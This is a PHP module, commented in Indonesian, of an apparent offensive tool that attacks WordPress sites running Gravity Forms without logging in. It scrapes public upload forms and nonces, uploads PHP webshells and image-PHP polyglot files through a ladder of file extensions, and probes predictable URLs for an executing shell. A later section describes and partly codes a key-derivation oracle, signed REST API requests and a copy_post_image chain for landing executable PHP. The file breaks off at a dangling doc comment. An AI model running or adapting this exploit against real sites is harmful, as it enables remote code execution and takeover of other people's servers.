<?php
/**
 * bbhx — mod-gravityforms
 * Modul unauth: Gravity Forms — form File Upload nulis file polyglot ke
 * wp-content/uploads/gravity_forms/<form>-<wp_hash(form)>/tmp/ (async multifile) atau
 * .../<y>/<m>/ (submit biasa, dipindah saat entry disimpan) dengan NAMA ASLI attacker.
 *
 * Fakta lab (GF 3.2.2 + WP 7.2, semua diverifikasi):
 *   - Dua jalur upload TANPA login:
 *     a. ASYNC multifile (field multipleFiles=true): endpoint `site_url/?gf_page=<upload_slug>`
 *        (GFCommon::get_upload_page_slug), nonce `_gform_file_upload_nonce_<form>_<field>`
 *        = wp_create_nonce("gform_file_upload_<form>_<field>") buat visitor anonim —KEBACA di
 *        halaman (div `gform_multifile_upload_<form>_<field>` attrs `data-settings` = JSON plupload:
 *        url, multipart_params form_id/field_id/nonce, filters, gf_vars.disallowed_extensions).
 *        Response JSON: {status:"ok",data:{temp_filename:"gf_<32rand>.<ext>",...}} -> URL PASTI.
 *        File NGONGKOL di tmp/ (cleanup cuma ngapus *.part > 5 jam).
 *     b. SYNC submit biasa (form action = URL halaman): gform_submit=<form>, is_submit_<form>=1,
 *        hidden inputs (state_<form> dll) + required field diisi dummy + input_<filefield>=@payload.
 *        File -> tmp/<uniq>_input_<fid>_<rand16>_<uuid>.<ext> -> pas entry disimpen DI-MOVE ke
 *        <y>/<m>/<NAMA ASLI>.<ext> (move_temp_file; nama counter <name>1.<ext> kalau bentrok).
 *        URL tidak dibocorin response -> diprobe (bulan ini/-1/+1 × counter).
 *   - Gate ekstensi (kenapa .php jarang mendarat):
 *     * deny-list GF (get_disallowed_file_extensions): php, phtml, pht? (NGGAK — pht gak diblok),
 *       php3-6, html, exe, js, phar, py, rb, tmp, dll + substring '.php.'.
 *     * >= 3.2.2 (CVE-2026-19513 ditambal "chunks for unsupported file types"):
 *       wp_check_filetype($name) harus punya ext+type -> cuma ekstensi yang DIKENAL WP mimes
 *       (jpg, jpeg, jpe, png, gif, webp, bmp, txt, pdf, mp3, dll). php/phtml/php7/php8/svg TIDAK
 *       ada di mimes default -> rung .php dkk cuma mendarat kalau site nambah upload_mimes filter.
 *     * sync is_invalid_file: check_type_and_ext (wp_check_filetype_and_ext — finfo konten harus
 *       cocok ekstensi) -> payload harus POLYGLOT (byte image valid + `<?php ... ?>` di ekor)
 *       buat ekstensi image; field allowedExtensions non-empty = gate tambahan (deny-list di-skip).
 *   - Jadi shell .php dari GF cuma mungkin kalau: (1) site nge-filter mimes nambah php/handler lain,
 *     atau (2) whitelisting dimatiin filter — kalau Enggak, yang mendarat = polyglot image
 *     (ke-upload, TIDAK dieksekusi server) → modul jujur lapor + shell bisa datang dari modul lain
 *     (mis. wp-rocket yang naruh .php beneran).
 *   - Nama direktori form: <form_id>-<wp_hash(form_id)>; wp_hash(form_id) = field "form_id" di
 *     dalam state_<form> (base64 JSON, PUBLIK di halaman) -> URL tmp/monthly DETERMINISTIC.
 *   - Version notes: 3.2.2 = hardening (mimes gate + chunk validation). < 3.2.2: async cuma kena
 *     deny-list (php7/php8/pht/shtml... bisa mendarat kalau deny-list lolos). Modul dicoba di
 *     SEMUA versi (primitive upload-nya fitur lama; yang beda cuma gate-nya).
 *
 * Efek samping: 1 entry per submit rung yang sukses (GF simpan entry) + file polyglot nempel di
 * uploads/gravity_forms/. Comment flood gak ada di sini; tiap rung 1 POST form.
 */

/** base64 image 1x1 valid per ekstensi (buat polyglot: finfo harus cocok sama ekstensi nama). */
function gf_img_b64($ext) {
    switch (strtolower((string) $ext)) {
        case 'jpg':
        case 'jpeg':
        case 'jpe':
            // 1x1 JPEG (finfo: image/jpeg)
            return '/9j/4AAQSkZJRgABAQEAYABgAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0aHBwcJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPDs0NDP/wAALCAABAAEBAREA/8QAFAABAAAAAAAAAAAAAAAAAAAACf/EABQQAQAAAAAAAAAAAAAAAAAAAAD/2gAIAQEAAD8AVN//2Q==';
        case 'png':
            return 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=';
        case 'gif':
            return 'R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7';
        case 'webp':
            return ap_webp_b64(); // 1x1 WebP valid (VP8 lossy)
        default:
            return '';
    }
}

/** MIME buat part file per ekstensi. */
function gf_img_mime($ext) {
    switch (strtolower((string) $ext)) {
        case 'jpg': case 'jpeg': case 'jpe': return 'image/jpeg';
        case 'png': return 'image/png';
        case 'gif': return 'image/gif';
        case 'webp': return 'image/webp';
        case 'svg': return 'image/svg+xml';
        default: return 'text/x-php';
    }
}

/** Isi payload per rung ekstensi: image bytes + tail shell (polyglot) atau tail doang. */
function gf_rung_content($ext) {
    $tail = ap_tail_code();
    $img = gf_img_b64($ext);
    if ($img !== '') return base64_decode($img) . "\n" . $tail;
    if (strtolower((string) $ext) === 'svg') {
        return '<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"></svg>' . "\n" . $tail;
    }
    return $tail; // php, phtml, php7, php8, pht, shtml, txt, ...
}

/** Ladder rung (prioritas: yg paling mungkin DIEKSEKUSI server dulu). */
function gf_rungs() {
    return [
        ['ext' => 'php',   'why' => '.php (butuh upload_mimes/filter nambah php)'],
        ['ext' => 'phtml', 'why' => '.phtml (handler Apache AddType)'],
        ['ext' => 'php7',  'why' => '.php7 (gak di deny-list GF; < 3.2.2)'],
        ['ext' => 'php8',  'why' => '.php8 (gak di deny-list GF; < 3.2.2)'],
        ['ext' => 'pht',   'why' => '.pht (gak di deny-list GF)'],
        ['ext' => 'shtml', 'why' => '.shtml (handler SSI+PHP)'],
        ['ext' => 'jpg',   'why' => 'polyglot JPEG+PHP'],
        ['ext' => 'webp',  'why' => 'polyglot WebP+PHP'],
        ['ext' => 'png',   'why' => 'polyglot PNG+PHP'],
        ['ext' => 'gif',   'why' => 'polyglot GIF+PHP'],
        ['ext' => 'txt',   'why' => '.txt polyglot (jarang dieksekusi)'],
        ['ext' => 'svg',   'why' => 'polyglot SVG+PHP'],
    ];
}

/** Tulis payload ke temp file (buat CURLFile). Return path. */
function gf_payload_file($content) {
    $f = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_gf_payload.bin';
    file_put_contents($f, $content);
    return $f;
}

/** Hash direktori form (wp_hash(form_id)) dari nilai state_<form> (base64 JSON publik di halaman). */
function gf_state_hash($stateValue) {
    $stateValue = trim((string) $stateValue);
    if ($stateValue === '') return '';
    $json = json_decode(base64_decode($stateValue), true);
    if (!is_array($json) || !isset($json[0])) return '';
    $vals = json_decode((string) $json[0], true);
    if (!is_array($vals)) return '';
    $h = isset($vals['form_id']) ? (string) $vals['form_id'] : '';
    return preg_match('/^[a-f0-9]{16,}$/i', $h) ? $h : '';
}

/**
 * Parse teks rules field File Upload GF ("Accepted file types: jpg, , Max. file size: 40 MB.").
 * Return ['allowed' => [ext...], 'empty_segment' => bool].
 * empty_segment = true kalau allow-list punya segmen kosong (mis. allowedExtensions "jpg," -> render "jpg, ,")
 * = precondition CVE-2026-118130 (GF <= 3.2.1; 3.2.2+ clean_extensions() buang segmen kosong).
 */
function gf_rules_parse($text) {
    $text = trim(html_entity_decode((string) $text, ENT_QUOTES, 'UTF-8'));
    $allowed = []; $empty = false;
    if ($text !== '' && preg_match('/Accepted file types:\s*([^<]*?)(?:,\s*Max\.\s*(?:file size|files)\b|\.\s*$|\s*$)/i', $text, $m)) {
        foreach (explode(',', $m[1]) as $t) {
            $t = strtolower(trim($t));
            if ($t === '') { $empty = true; continue; }
            if (!preg_match('/^[a-z0-9]{1,9}$/', $t)) continue;
            if (in_array($t, ['max', 'min', 'file', 'files', 'size', 'mb', 'kb', 'gb', 'or', 'and'], true)) continue;
            if (!in_array($t, $allowed, true)) $allowed[] = $t;
        }
    }
    return ['allowed' => $allowed, 'empty_segment' => $empty];
}

/**
 * Parse form Gravity Forms + field File Upload dari HTML satu halaman.
 * Return list config: [page, form_id, action, field_id, hidden, values, settings, dir_hash, rules_allowed,
 *                      post_image_field, empty_segment, field_hidden].
 */
function gf_parse_forms($html, $pageUrl) {
    $out = [];
    if (!preg_match_all('/<form\b([^>]*)>(.*?)<\/form>/is', (string) $html, $fm, PREG_SET_ORDER)) return $out;
    foreach ($fm as $f) {
        $a = $f[1]; $inner = $f[2]; $ftag = '<form ' . $a . '>';
        $formId = (string) bbhx_attr($ftag, 'data-formid', '');
        if ($formId === '' && preg_match('/\bgform_(\d+)\b/i', $a, $m)) $formId = $m[1];
        if ($formId === '' || !ctype_digit($formId)) continue;

        // field file upload:
        //  a) multifile (plupload): <div id='gform_multifile_upload_<form>_<field>' class='gform_fileupload_multifile' data-settings='{...}'>
        //     (GAK ada <input type=file> — browse button) + JSON plupload (url endpoint, nonce, dll)
        //  b) single: <input type='file' name='input_<N>'>
        $fileField = 0; $settings = null;
        if (preg_match_all('/<div\b[^>]*>/i', $inner, $dm, PREG_SET_ORDER)) {
            foreach ($dm as $d) {
                $tag = $d[0];
                if (!preg_match('/\bgform_fileupload_multifile\b/i', $tag)) continue;
                if (preg_match('/\bgform_multifile_upload_(\d+)_(\d+)\b/i', $tag, $mm)) {
                    $fileField = (int) $mm[2];
                }
                $raw = (string) bbhx_attr($tag, 'data-settings', '');
                if ($raw === '') continue;
                $j = json_decode($raw, true);
                if (is_array($j) && !empty($j['url']) && !empty($j['multipart_params'])) { $settings = $j; break; }
            }
        }
        if ($fileField === 0) {
            if (preg_match_all('/<input\b[^>]*>/i', $inner, $tm, PREG_SET_ORDER)) {
                foreach ($tm as $t) {
                    $tag = $t[0];
                    if (strtolower((string) bbhx_attr($tag, 'type', '')) !== 'file') continue;
                    $name = (string) bbhx_attr($tag, 'name', '');
                    if (preg_match('/^input_(\d+)$/', $name, $m)) { $fileField = (int) $m[1]; break; }
                }
            }
        }
        // field post_image (CVE-2026-121566 / copy_post_image): container ginput_container_post_image
        // + file input di dalamnya. Form post juga punya post_title dst (bisa kosong -> default title).
        $postImageField = 0;
        $picPos = stripos($inner, 'ginput_container_post_image');
        if ($picPos !== false) {
            $picSeg = substr($inner, $picPos, 1500);
            if (preg_match_all('/<input\b[^>]*>/i', $picSeg, $pim, PREG_SET_ORDER)) {
                foreach ($pim as $pt) {
                    $ptag = $pt[0];
                    if (strtolower((string) bbhx_attr($ptag, 'type', '')) !== 'file') continue;
                    $pname = (string) bbhx_attr($ptag, 'name', '');
                    if (preg_match('/^input_(\d+)$/', $pname, $pnm)) { $postImageField = (int) $pnm[1]; break; }
                }
            }
        }
        if ($fileField === 0 && $postImageField === 0) continue; // form tanpa File Upload / post_image field

        // hidden + isian required
        $hidden = []; $values = []; $rulesAllowed = null; $emptySegment = false; $fieldHidden = false;
        $rulesId = $fileField > 0 ? $fileField : $postImageField;
        $rulesRaw = '';
        if ($rulesId > 0 && preg_match('/<span\b[^>]*\bid=(["\'])gfield_upload_rules_' . preg_quote($formId, '/') . '_' . (int) $rulesId . '\1[^>]*>([^<]*)<\/span>/i', $inner, $rm)) {
            $rulesRaw = $rm[2];
        } elseif (preg_match('/Accepted file types:\s*[^<]+/i', $inner, $rm)) {
            $rulesRaw = $rm[0];
        }
        if ($rulesRaw !== '') {
            $rp = gf_rules_parse($rulesRaw);
            if ($rp['allowed'] !== []) $rulesAllowed = $rp['allowed'];
            $emptySegment = $rp['empty_segment'];
        }
        // field fileupload hidden? wrapper <div id="field_<form>_<fid>" class="gfield ... gfield_visibility_hidden">
        // (hidden = validasi field di-skip GFFormDisplay::is_field_validation_supported, upload_submission_tmp_files tetep jalan)
        $hidId = $fileField > 0 ? $fileField : $postImageField;
        if ($hidId > 0 && preg_match('/<div\b[^>]*\bid=(["\'])field_' . preg_quote($formId, '/') . '_' . (int) $hidId . '\1[^>]*>/i', $inner, $fdiv)) {
            $fcls = (string) bbhx_attr($fdiv[0], 'class', '');
            if (preg_match('/\bgfield_visibility_hidden\b/i', $fcls)) $fieldHidden = true;
        }
        if (preg_match_all('/<(input|textarea|select)\b[^>]*>/i', $inner, $sm2, PREG_SET_ORDER)) {
            foreach ($sm2 as $t) {
                $kind = strtolower($t[1]); $tag = $t[0];
                $name = (string) bbhx_attr($tag, 'name', '');
                if ($name === '') continue;
                $type = $kind === 'textarea' ? 'textarea' : strtolower((string) bbhx_attr($tag, 'type', 'text'));
                if ($type === 'file') continue;
                if ($type === 'hidden') { $hidden[$name] = (string) bbhx_attr($tag, 'value', ''); continue; }
                if (in_array($type, ['submit', 'button', 'image', 'reset'], true)) continue;
                $req = bbhx_has_attr($tag, 'required') || bbhx_has_attr($tag, 'aria-required');
                $val = (string) bbhx_attr($tag, 'value', '');
                if ($req && !isset($values[$name])) {
                    if ($kind === 'textarea') $values[$name] = 'bbhx';
                    elseif ($type === 'radio' || $type === 'checkbox') $values[$name] = 'on';
                    else $values[$name] = bbhx_dummy_value($type, $name, $val);
                }
            }
        }
        // select required -> opsi selected/pertama
        if (preg_match_all('/<select\b([^>]*)>(.*?)<\/select>/is', $inner, $cm, PREG_SET_ORDER)) {
            foreach ($cm as $c) {
                $stag = '<select ' . $c[1] . '>';
                $name = (string) bbhx_attr($stag, 'name', '');
                if ($name === '' || isset($values[$name])) continue;
                $req = bbhx_has_attr($stag, 'required') || bbhx_has_attr($stag, 'aria-required');
                if (!$req) continue;
                $val = ''; $first = '';
                if (preg_match_all('/<option\b[^>]*>/i', $c[2], $om, PREG_SET_ORDER)) {
                    foreach ($om as $o) {
                        $otag = $o[0];
                        $v = (string) bbhx_attr($otag, 'value', '');
                        if ($first === '' && $v !== '') $first = $v;
                        if (bbhx_has_attr($otag, 'selected')) { $val = $v; break; }
                    }
                }
                $values[$name] = $val !== '' ? $val : $first;
            }
        }

        $action = (string) bbhx_attr($ftag, 'action', '');
        if ($action === '') $action = $pageUrl;

        $out[] = [
            'page' => $pageUrl, 'form_id' => $formId, 'action' => h_abs($action, $pageUrl),
            'field_id' => $fileField, 'hidden' => $hidden, 'values' => $values,
            'settings' => $settings,
            'dir_hash' => gf_state_hash($hidden['state_' . $formId] ?? ''),
            'rules_allowed' => $rulesAllowed,
            'post_image_field' => $postImageField,
            'empty_segment' => $emptySegment,
            'field_hidden' => $fieldHidden,
        ];
    }
    return $out;
}

/** absolut-kan action URL relatif thd halaman. */
function h_abs($url, $pageUrl) {
    if (preg_match('#^https?://#i', (string) $url)) return (string) $url;
    $p = parse_url((string) $pageUrl);
    $origin = ($p['scheme'] ?? 'http') . '://' . ($p['host'] ?? '') . (isset($p['port']) ? ':' . $p['port'] : '');
    return $origin . '/' . ltrim((string) $url, '/');
}

/** Ekstrak temp_filename dari response JSON async. */
function gf_parse_async_resp($body) {
    $j = json_decode((string) preg_replace('/^\xEF\xBB\xBF/', '', (string) $body), true);
    if (!is_array($j)) return ['ok' => false, 'reason' => 'response bukan JSON: ' . substr(trim(strip_tags((string) $body)), 0, 120)];
    if (($j['status'] ?? '') !== 'ok') {
        $msg = $j['error']['message'] ?? json_encode($j['error'] ?? $j);
        return ['ok' => false, 'reason' => 'ditolak: ' . substr((string) $msg, 0, 140)];
    }
    $tf = $j['data']['temp_filename'] ?? '';
    if (!is_string($tf) || $tf === '' || !preg_match('/^[A-Za-z0-9._-]+$/', $tf)) {
        return ['ok' => false, 'reason' => 'temp_filename gak valid'];
    }
    return ['ok' => true, 'temp' => $tf];
}

/** Kandidat URL mendarat (sync: <y>/<m>/<nama+counter>; async: tmp/<temp_filename>). */
function gf_landing_urls($uploadsUrl, array $cfg, $baseName, $ext, $tempFilename = '') {
    $urls = [];
    $up = rtrim((string) $uploadsUrl, '/');
    $dir = $up . '/gravity_forms/' . $cfg['form_id'] . ($cfg['dir_hash'] !== '' ? '-' . $cfg['dir_hash'] : '');
    if ($tempFilename !== '' && $cfg['dir_hash'] !== '') {
        $urls[] = $dir . '/tmp/' . $tempFilename;
    }
    if ($cfg['dir_hash'] !== '') {
        $t = time();
        $months = [date('Y/m', $t), date('Y/m', strtotime('-1 month', $t)), date('Y/m', strtotime('+1 month', $t))];
        foreach (array_unique($months) as $ym) {
            foreach ([$baseName . '.' . $ext, $baseName . '1.' . $ext, $baseName . '2.' . $ext] as $cand) {
                $urls[] = $dir . '/' . $ym . '/' . $cand;
            }
        }
    }
    return $urls;
}

/** Saringan rung berdasarkan ekstensi yang diizinkan field (data-settings / rules / asumsi). */
function gf_filter_rungs(array $rungs, array $cfg) {
    $allowed = null; $disallowed = [];
    if (is_array($cfg['settings'] ?? null)) {
        $mp = $cfg['settings']['multipart_params'] ?? [];
        $exts = $cfg['settings']['filters']['mime_types'][0]['extensions'] ?? '*';
        if ($exts !== '*' && is_string($exts)) {
            $allowed = array_values(array_filter(array_map('trim', explode(',', strtolower($exts)))));
        }
        foreach ((array) ($cfg['settings']['gf_vars']['disallowed_extensions'] ?? []) as $d) {
            $disallowed[] = strtolower((string) $d);
        }
    }
    if ($allowed === null && !empty($cfg['rules_allowed'])) {
        $allowed = array_values(array_filter(array_map(function ($x) { return strtolower(trim($x)); }, $cfg['rules_allowed'])));
    }
    $out = [];
    foreach ($rungs as $r) {
        if ($allowed !== null && !in_array($r['ext'], $allowed, true)) continue;
        if ($disallowed !== [] && in_array($r['ext'], $disallowed, true)) continue;
        if (strpos($r['ext'], '.php.') !== false) continue;
        $out[] = $r;
    }
    return $out;
}

/**
 * Modul unauth Gravity Forms.
 * Return URL shell (atau null) — jujur kalau file mendarat tapi gak dieksekusi.
 *
 * @param array  $opts       opsi CLI.
 * @param string $shellName  nama shell (basis nama file payload).
 * @param string $uploadsUrl baseurl uploads.
 * @param bool   $knownPatched versi > 3.2.1 -> catatan (tetap dicoba).
 * @param string|null $version versi terdeteksi.
 */
function try_gravityforms(Http $h, $shellName, array $opts, $uploadsUrl, $knownPatched = false, $version = null) {
    if (!class_exists('CURLFile')) { warn('gravityforms: butuh CURLFile'); return null; }
    $baseName = preg_replace('/[^A-Za-z0-9._-]/', '', (string) pathinfo((string) $shellName, PATHINFO_FILENAME));
    if ($baseName === '' || $baseName === '.') $baseName = 'bbhx';

    if ($knownPatched) {
        dim('catatan: gravityforms ' . $version . ' > 3.2.1 (3.2.2 = hardening: gate wp_check_filetype + '
            . 'validasi chunk) — primitive upload tetap dicoba; .php cuma mendarat kalau site nambah '
            . 'upload_mimes / matiin whitelisting, selainya polyglot image (upload, bukan eksekusi)');
    }

    // ---- cari halaman yang punya form GF + field File Upload
    $pages = bbhx_page_urls($h);
    dbg('gravityforms: ' . count($pages) . ' halaman kandidat');
    $cfgs = []; $seen = []; $sawForm = false;
    foreach ($pages as $pu) {
        if (count($cfgs) >= 2) break;
        $r = bbhx_fetch_page($h, $pu);
        if ($r['code'] !== 200) continue;
        if (stripos($r['body'], 'gform') === false && stripos($r['body'], 'gravityform') === false) continue;
        foreach (gf_parse_forms($r['body'], $pu) as $c) {
            $sawForm = true;
            if (isset($seen[$c['form_id']])) continue;
            $seen[$c['form_id']] = true;
            $cfgs[] = $c;
            if (count($cfgs) >= 2) break;
        }
    }
    if (!$cfgs) {
        warn('gravityforms: form + field File Upload gak ketemu di ' . count($pages) . ' halaman kandidat'
            . ($sawForm ? ' (form ketemu tapi gak ada field file upload?)' : ''));
        return null;
    }

    $attempts = 0; $landed = []; $reason = '';
    foreach ($cfgs as $c) {
        $rungs = gf_filter_rungs(gf_rungs(), $c);
        $mode = $c['settings'] ? 'async multifile (' . $c['settings']['url'] . ')' : 'sync submit (' . $c['action'] . ')';
        info('coba form GF: form_id=' . $c['form_id'] . ' field input_' . $c['field_id'] . ' mode=' . $mode
            . ($c['dir_hash'] !== '' ? ' dir=<hash ' . substr($c['dir_hash'], 0, 8) . '...>' : ' dir=? (state gak ada!)')
            . ' rung=' . count($rungs));
        if (!$rungs) {
            $reason = 'form ' . $c['form_id'] . ': gak ada rung ekstensi yang lolos filter field (allowed='
                . json_encode($c['rules_allowed'] ?? ($c['settings']['filters']['mime_types'][0]['extensions'] ?? '?')) . ')';
            warn('gravityforms: ' . $reason);
            continue;
        }
        foreach ($rungs as $rung) {
            $ext = $rung['ext'];
            $name = $baseName . '.' . $ext;
            $payload = gf_payload_file(gf_rung_content($ext));
            $file = new CURLFile($payload, gf_img_mime($ext), $name);
            $resp = null;
            if ($c['settings']) {
                // ---- async multifile: endpoint + nonce dari data-settings
                $post = [];
                foreach ($c['settings']['multipart_params'] as $k => $v) $post[$k] = $v;
                $post['gform_unique_id'] = 'bbhx' . bin2hex(random_bytes(4));
                $post['original_filename'] = $name;
                $post['name'] = $name;
                $fname = !empty($c['settings']['file_data_name']) ? $c['settings']['file_data_name'] : 'file';
                $post[$fname] = $file;
                $resp = $h->request($c['settings']['url'], $post);
                $parsed = gf_parse_async_resp($resp['body']);
                if (!$parsed['ok']) {
                    dbg('gf async ' . $name . ': ' . $parsed['reason'] . ' (code ' . $resp['code'] . ')');
                    $reason = 'async ' . $name . ': ' . $parsed['reason'];
                    continue;
                }
                $attempts++;
                $cands = gf_landing_urls($uploadsUrl, $c, $baseName, $ext, $parsed['temp']);
                info('gf async ok: temp_filename=' . $parsed['temp'] . ' -> probe ' . count($cands) . ' URL');
            } else {
                // ---- sync submit biasa
                $post = ['gform_submit' => $c['form_id'], 'is_submit_' . $c['form_id'] => '1'];
                foreach ($c['hidden'] as $k => $v) $post[$k] = $v;
                foreach ($c['values'] as $k => $v) $post[$k] = $v;
                $post['gform_target_page_number_' . $c['form_id']] = '0';
                $post['gform_source_page_number_' . $c['form_id']] = '0';
                $post['input_' . $c['field_id']] = $file;
                $resp = $h->request($c['action'], $post);
                if ($resp['code'] !== 200) {
                    dbg('gf sync ' . $name . ': code ' . $resp['code']);
                    $reason = 'sync ' . $name . ': HTTP ' . $resp['code'];
                    continue;
                }
                $attempts++;
                $cands = gf_landing_urls($uploadsUrl, $c, $baseName, $ext);
            }
            // Form post (post_image): submit biasa bisa memicu create_post -> copy_post_image yang nyalin
            // file ke media dir <Y>/<M> (langsung dieksekusi). Probe media dir DULU biar gak submit dua kali
            // (try_gravityforms udah dapet shell; gf_try_copy_post_image gak perlu jalan -> gak ada file kembar).
            $cpiCands = !empty($c['post_image_field']) ? gf_cpi_landing_urls($uploadsUrl, $c, $baseName, $ext) : [];
            if ($cpiCands) $cands = array_values(array_unique(array_merge($cpiCands, $cands)));
            $rungLanded = false;
            foreach ($cands as $cu) {
                // satu request aksi php + token acak (token gak ada di URL): 200+token = eksekusi;
                // 200 + source shell (polyglot/php mentah) = mendarat statis; 200 lain (404 page) = bukan apa-apa
                $p = verify_shell_probe($h, $cu);
                $rv = $h->request($p['url']);
                if ($rv['code'] === 200 && has($rv['body'], $p['token'])) {
                    ok('gravityforms: shell ' . $name . ' ke-upload DAN dieksekusi -> ' . $cu);
                    record('gravityforms', ['form' => $c['form_id'], 'mode' => $c['settings'] ? 'async' : 'sync', 'name' => $name, 'shell' => $cu]);
                    if ($cpiCands && in_array($cu, $cpiCands, true)) {
                        record('gravityforms_cpi', ['form' => $c['form_id'], 'name' => $name, 'shell' => $cu, 'mode' => 'copy_post_image']);
                    }
                    return $cu;
                }
                if ($rv['code'] === 200 && (has($rv['body'], 'bbhx webshell') || has($rv['body'], 'BBHX_KEY'))) {
                    $landed[] = $cu; $rungLanded = true;
                    if (!$cpiCands) break; // tanpa post_image: kandidat pertama yang mendarat udah cukup
                }
            }
            if ($rungLanded) break; // udah ada yang mendarat (statis) — rung berikutnya satu keluarga, sama aja
        }
        if ($landed !== []) {
            break;
        }
    }

    if ($landed !== []) {
        $u = $landed[0];
        warn('gravityforms: file MENDARAT tapi TIDAK dieksekusi sbg PHP: ' . $u);
        dim('polyglot ' . basename($u) . ' = image valid + shell PHP di ekor; server gak nge-map ekstensi itu ke PHP handler '
            . '(.php baru mendarat kalau site nambah upload_mimes filter / matiin whitelisting GF)');
        dim('shell mungkin datang dari modul lain (mis. wp-rocket) atau jalur login');
        record('gravityforms', ['shell' => null, 'landed' => $landed, 'attempts' => $attempts]);
        return null;
    }
    if ($reason !== '') dim('gravityforms: ' . $reason);
    warn('gravityforms: ' . $attempts . ' percobaan submit, file gak mendarat di kandidat URL. '
        . 'Kemungkinan: field fileupload dibatasi ekstensi/required, form requires login, submit divalidasi '
        . 'tolak, atau uploads di-alias (path kandidat dari ' . $uploadsUrl . ')');
    record('gravityforms', ['shell' => null, 'attempts' => $attempts, 'reason' => $reason]);
    return null;
}

// ================================================================== CVE-2026-121566 (copy_post_image)
//
// Rantai (semua diverifikasi di lab GF 3.2.2 + WP 7.2):
//   1. Oracle wp_hash() via admin-ajax `gform_submit_form` (GF_Ajax_Handler::submit_form, nopriv).
//      GFFormDisplay state_<form>.url = [wp_hash(url), wp_hash(base sebelum '?')] (State_Handler::add_url).
//      - current_page_url = <site_url>?a:   -> base = site_url -> wp_hash(site_url) = dasar PUBLIC key
//      - current_page_url = <email>?/?a:b   -> base = email    -> wp_hash(email)    = dasar PRIVATE key
//      Triik '/?': wp_kses_bad_protocol_once skip strip protocol bila bagian sebelum ':' memuat '/?',
//      dan esc_url gak prepend 'http://' karena string udah ada ':' -> base = email persis.
//      Default REST v1 key (GFWEBAPI): public = substr(wp_hash(site_url),0,10), private = substr(wp_hash(admin_email),0,15).
//   2. REST v1 (gfapi_route) dgn signature HMAC-SHA1 "pub:METHOD:path:expires" pakai private key.
//   3. copy_post_image (GFFormsModel::create_post -> media_handle_upload): field post_image nyimpen URL;
//      create_post nge-COPY file itu ke wp_upload_dir() (media dir <Y>/<M>) pake wp_basename($url) ->
//      ekstensi NGgak divalidasi di sini. Jadi kalau URL post_image berakhiran .php (dan file sumbernya
//      udah mendarat di gravity_forms/<form>-<hash>/<y>/<m>/), .php ke-copy ke media dir + DIEKSEKUSI.
//   4. Sumber .php: field post_image itu sendiri (file upload input). Gate-nya is_invalid_file
//      (allow-list field -> skip deny-list; match_file_extension) + check_type_and_ext
//      (wp_check_filetype_and_ext: finfo konten harus cocok mime ekstensi). Jadi .php mendarat kalau
//      (a) allowedExtensions field memuat ekstensi payload ATAU site buang ekstensi itu dari deny-list GF,
//      DAN (b) mimes site memetakan ekstensi ke tipe yang cocok finfo (php -> text/x-php).
//      Tanpa itu: polyglot image (jpg/png/gif/webp) mendarat + ke-copy, TIDAK dieksekusi.

/** Parse state url (wp_hash) dari respons JSON admin-ajax gform_submit_form. Pure (buat selftest). */
function gf_oracle_state_url($body, $formId) {
    $body = (string) $body;
    $i = strpos($body, '{');
    $j = strrpos($body, '}');
    if ($i === false || $j === false || $j <= $i) return null;
    $data = json_decode(substr($body, $i, $j - $i + 1), true);
    if (!is_array($data)) return null;
    $markup = $data['data']['form_markup'] ?? '';
    if (!is_string($markup)) return null;
    if (!preg_match("/name='state_" . (int) $formId . "' value='([^']+)'/", $markup, $sm)) return null;
    $arr = json_decode((string) base64_decode($sm[1]), true);
    if (!is_array($arr) || !isset($arr[0])) return null;
    $state = json_decode((string) $arr[0], true);
    if (!is_array($state) || !isset($state['url'])) return null;
    return $state['url'];
}

/**
 * Oracle wp_hash() -> REST v1 default keys. Return ['pub','priv','priv_email','site_url'] | null.
 * $emails = kandidat admin_email (urutan); yang pertama ke-hash dipakai buat private key.
 */
function gf_oracle_keys(Http $h, $pageUrl, $formId, array $emails = []) {
    $r = bbhx_fetch_page($h, $pageUrl);
    if ($r['code'] !== 200 || !preg_match('/"ajax_submission_nonce"\s*:\s*"([a-f0-9]+)"/', (string) $r['body'], $m)) return null;
    $nonce = $m[1];
    $ajax = $h->u('/wp-admin/admin-ajax.php');
    $oracle = function ($curUrl) use ($h, $ajax, $nonce, $formId) {
        $post = [
            'action' => 'gform_submit_form', 'gform_ajax_nonce' => $nonce, 'form_id' => (string) $formId,
            'current_page_url' => $curUrl,
            'gform_target_page_number_' . (int) $formId => '0',
            'gform_source_page_number_' . (int) $formId => '0',
            'gform_theme' => 'gravity-theme',
        ];
        $resp = $h->request($ajax, $post);
        return gf_oracle_state_url($resp['body'], $formId);
    };
    $siteUrl = rtrim((string) $h->base, '/');
    $pubHash = $oracle($siteUrl . '?a:');
    $pubRaw = is_array($pubHash) ? (string) ($pubHash[1] ?? ($pubHash[0] ?? '')) : (string) $pubHash;
    $pub = preg_match('/^[a-f0-9]{32,}$/i', $pubRaw) ? substr($pubRaw, 0, 10) : null;
    $priv = null; $privEmail = null;
    foreach ($emails as $em) {
        $em = trim((string) $em);
        if ($em === '') continue;
        $h2 = $oracle($em . '?/?a:b');
        $hRaw = is_array($h2) ? (string) ($h2[1] ?? ($h2[0] ?? '')) : (string) $h2;
        if (preg_match('/^[a-f0-9]{32,}$/i', $hRaw)) { $priv = substr($hRaw, 0, 15); $privEmail = $em; break; }
    }
    return $pub !== null ? ['pub' => $pub, 'priv' => $priv, 'priv_email' => $privEmail, 'site_url' => $siteUrl] : null;
}

/** URL REST v1 bertanda tangan (signature HMAC-SHA1 "pub:METHOD:path:expires"). Pure (buat selftest). */
function gf_rest_signed_url($base, $route, $method, $pub, $priv, $expires = null) {
    $route = (string) $route;
    $method = strtoupper((string) $method);
    $expires = $expires !== null ? (int) $expires : time() + 600;
    $sig = base64_encode(hash_hmac('sha1', $pub . ':' . $method . ':' . strtolower($route) . ':' . $expires, (string) $priv, true));
    $q = [
        'gfapi_route' => $route,
        'api_key' => $pub,
        'expires' => (string) $expires,
        'signature' => $sig,
    ];
    return rtrim((string) $base, '/') . '/?' . http_build_query($q, '', '&');
}

/** Kandidat URL mendarat buat vektor copy_post_image: media dir <Y>/<M> (tujuan copy) + gravity_forms <y>/<m> (sumber). */
